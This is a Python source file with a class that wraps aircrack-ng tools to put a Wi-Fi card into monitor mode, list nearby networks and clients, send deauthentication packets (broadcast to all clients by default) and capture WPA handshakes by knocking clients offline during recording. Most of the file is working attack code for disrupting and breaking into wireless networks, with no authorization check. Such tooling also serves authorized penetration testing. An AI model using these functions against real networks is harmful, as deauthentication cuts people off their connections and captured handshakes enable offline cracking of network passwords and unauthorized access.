import subprocess
import os
import csv
import time
import signal
import threading
from typing import List, Dict, Optional

class WifiController:
    def __init__(self):
        if os.getuid() != 0:
            print("Warning: This script should probably be run as root for Wi-Fi manipulation.")

    def run_command(self, cmd: List[str], capture=True) -> str:
        try:
            print(f"[*] Executing: {' '.join(cmd)}")
            result = subprocess.run(cmd, capture_output=capture, text=True, check=True)
            return result.stdout if capture else ""
        except subprocess.CalledProcessError as e:
            error_msg = e.stderr if e.stderr else str(e)
            print(f"[-] Command failed: {error_msg}")
            return f"Error: {error_msg}"
        except Exception as e:
            print(f"[-] Unexpected error: {e}")
            return f"Error: {e}"

    def get_interfaces(self) -> List[str]:
        output = self.run_command(["iw", "dev"])
        interfaces = []
        for line in output.split('\n'):
            if "Interface" in line:
                interfaces.append(line.split()[1])
        return interfaces

    def start_monitor_mode(self, interface: str) -> Optional[str]:
        print(f"[*] Starting monitor mode on {interface}...")
        
        # Kill conflicting processes first (standard practice for airmon-ng)
        self.run_command(["airmon-ng", "check", "kill"])
        
        # Start monitor mode
        self.run_command(["airmon-ng", "start", interface])
        
        # Airmon-ng usually renames the interface or adds 'mon'
        # Let's find the new monitor interface
        time.sleep(2)
        new_interfaces = self.get_interfaces()
        for iface in new_interfaces:
            # Check if this interface is now in monitor mode
            info = self.run_command(["iw", "dev", iface, "info"])
            if "type monitor" in info:
                print(f"[+] Monitor mode active on {iface}")
                return iface
        
        print(f"[-] Failed to confirm monitor mode on any interface.")
        return None

    def stop_monitor_mode(self, interface: str) -> bool:
        print(f"[*] Stopping monitor mode on {interface}...")
        self.run_command(["airmon-ng", "stop", interface])
        self.run_command(["systemctl", "restart", "NetworkManager"], capture=False)
        return True

    def scan_networks(self, interface: str, duration: int = 1000) -> List[Dict]:
        """
        Scanning networks generator. Yields the latest network list every 2 seconds.
        """
        temp_file = "/tmp/scan_results"
        # Clean up old files
        for ext in ['csv', 'cap', 'kismet.csv', 'kismet.netxml', 'log.csv']:
            path = f"{temp_file}-01.{ext}"
            if os.path.exists(path):
                try: os.remove(path)
                except: pass

        # Ensure interface is UP and unblocked
        self.run_command(["rfkill", "unblock", "wifi"])
        self.run_command(["ip", "link", "set", interface, "up"])

        cmd = [
            "airodump-ng",
            interface,
            "--write", temp_file,
            "--output-format", "csv",
            "--ignore-negative-one"
        ]

        proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True)
        csv_path = f"{temp_file}-01.csv"
        
        try:
            start_time = time.time()
            while time.time() - start_time < duration:
                if proc.poll() is not None:
                    break
                
                networks = self._parse_scan_csv(csv_path)
                yield networks
                time.sleep(2)
        finally:
            proc.send_signal(signal.SIGINT)
            proc.wait(timeout=5)
            # Final yield
            yield self._parse_scan_csv(csv_path)

    def _parse_scan_csv(self, csv_path: str) -> List[Dict]:
        networks = []
        if not os.path.exists(csv_path):
            return []
            
        try:
            with open(csv_path, 'r', encoding='utf-8', errors='ignore') as f:
                content = f.read()
            
            parts = content.split('\n\n')
            if not parts: return []
            
            ap_section = parts[0].strip()
            if not ap_section: return []
            
            lines = ap_section.splitlines()
            if len(lines) < 2: return []
            
            # Find exactly where 'BSSID' starts
            header_index = -1
            for i, line in enumerate(lines):
                if 'BSSID' in line:
                    header_index = i
                    break
            
            if header_index == -1: return []
            
            header = [h.strip() for h in lines[header_index].split(',')]
            
            for line in lines[header_index + 1:]:
                cols = [c.strip() for c in line.split(',')]
                if len(cols) < len(header): continue
                
                data = dict(zip(header, cols))
                bssid = data.get('BSSID', '').upper()
                
                if bssid and len(bssid) == 17 and bssid != "BSSID":
                    if not any(n['bssid'] == bssid for n in networks):
                        networks.append({
                            'bssid': bssid,
                            'channel': data.get('channel', '0'),
                            'essid': data.get('ESSID', '<hidden>'),
                            'privacy': data.get('Privacy', ''),
                            'cipher': data.get('Cipher', ''),
                            'auth': data.get('Authentication', ''),
                            'power': data.get('Power', '-1')
                        })
        except:
            pass
            
        # Sort by power
        networks.sort(key=lambda x: int(x['power']) if x['power'].replace('-','').isdigit() else -100, reverse=True)
        return networks

    def scan_clients(self, interface: str, bssid: str, channel: str, duration: int = 15) -> List[Dict]:
        temp_file = "/tmp/client_results"
        for ext in ['csv', 'cap', 'kismet.csv', 'kismet.netxml', 'log.csv']:
            path = f"{temp_file}-01.{ext}"
            if os.path.exists(path):
                os.remove(path)

        # Ensure interface is UP and on correct channel
        self.run_command(["ip", "link", "set", interface, "up"])
        self.run_command(["iw", "dev", interface, "set", "channel", channel])

        cmd = [
            "airodump-ng",
            interface,
            "--bssid", bssid,
            "--channel", channel,
            "--write", temp_file,
            "--output-format", "csv"
        ]

        print(f"[*] Scanning for clients on {bssid} (CH: {channel}) for {duration} seconds...")
        proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True)
        
        csv_path = f"{temp_file}-01.csv"
        
        try:
            start_time = time.time()
            while time.time() - start_time < duration:
                if proc.poll() is not None:
                    _, err = proc.communicate()
                    print(f"[-] Airodump error: {err.strip()}")
                    break
                
                if os.path.exists(csv_path):
                    try:
                        with open(csv_path, 'r') as f:
                            content = f.read()
                            parts = content.split('\n\n')
                            if len(parts) > 1:
                                client_lines = parts[1].strip().splitlines()
                                if len(client_lines) > 1:
                                    count = len(client_lines) - 1
                                    print(f"[*] Discovered {count} clients so far...", end='\r')
                    except: pass
                time.sleep(2)
        finally:
            print("\n[*] Finishing scan...")
            proc.send_signal(signal.SIGINT)
            proc.wait(timeout=5)

        clients = []
        if os.path.exists(csv_path):
            try:
                with open(csv_path, 'r') as f:
                    content = f.read()
                
                parts = content.split('\n\n')
                if len(parts) < 2: return []
                
                client_section = parts[1].strip()
                lines = client_section.splitlines()
                if not lines: return []
                
                header = [h.strip() for h in lines[0].split(',')]
                for line in lines[1:]:
                    cols = [c.strip() for c in line.split(',')]
                    if len(cols) < len(header): continue
                    
                    data = dict(zip(header, cols))
                    if data.get('Station MAC'):
                        clients.append({
                            'mac': data.get('Station MAC', ''),
                            'bssid': data.get('BSSID', ''),
                            'power': data.get('Power', '-1'),
                            'packets': data.get('# packets', '0')
                        })
            except Exception as e:
                print(f"[-] Error parsing CSV: {e}")
        
        return clients

    def deauth(self, interface: str, bssid: str, client_mac: str = "FF:FF:FF:FF:FF:FF", count: int = 5):
        print(f"[*] Sending {count} deauth packets to {client_mac} on {bssid}...")
        
        # Ensure interface is UP
        self.run_command(["ip", "link", "set", interface, "up"])
        
        cmd = [
            "aireplay-ng",
            "--deauth", str(count),
            "-a", bssid,
            "-c", client_mac,
            interface
        ]
        return self.run_command(cmd)

    def capture_handshake(self, interface: str, bssid: str, channel: str, duration: int = 60, output_name: str = "handshake"):
        print(f"[*] Attempting to capture handshake on {bssid} (CH: {channel})...")
        
        # Ensure UP and on correct channel
        self.run_command(["ip", "link", "set", interface, "up"])
        self.run_command(["iw", "dev", interface, "set", "channel", channel])
        
        cmd = [
            "airodump-ng",
            interface,
            "--bssid", bssid,
            "--channel", channel,
            "--write", output_name,
            "--output-format", "pcap"
        ]
        
        proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True)
        
        # Send a few deauths after a few seconds to force reconnection
        def delayed_deauth():
            time.sleep(5)
            self.deauth(interface, bssid, count=10)
        
        threading.Thread(target=delayed_deauth, daemon=True).start()
        
        print(f"[*] Monitoring for handshake for {duration} seconds...")
        time.sleep(duration)
        proc.send_signal(signal.SIGINT)
        proc.wait()
        
        cap_file = f"{output_name}-01.cap"
        if os.path.exists(cap_file):
            print(f"[+] Capture saved to {cap_file}")
            return cap_file
        return None

if __name__ == "__main__":
    # Example usage (must be root)
    wifi = WifiController()
    ifaces = wifi.get_interfaces()
    print(f"Available interfaces: {ifaces}")
    
    # This is just a boilerplate, real usage would require specific interface
    # wifi.start_monitor_mode("wlan1")
    # nets = wifi.scan_networks("wlan1mon", duration=5)
    # print(nets)
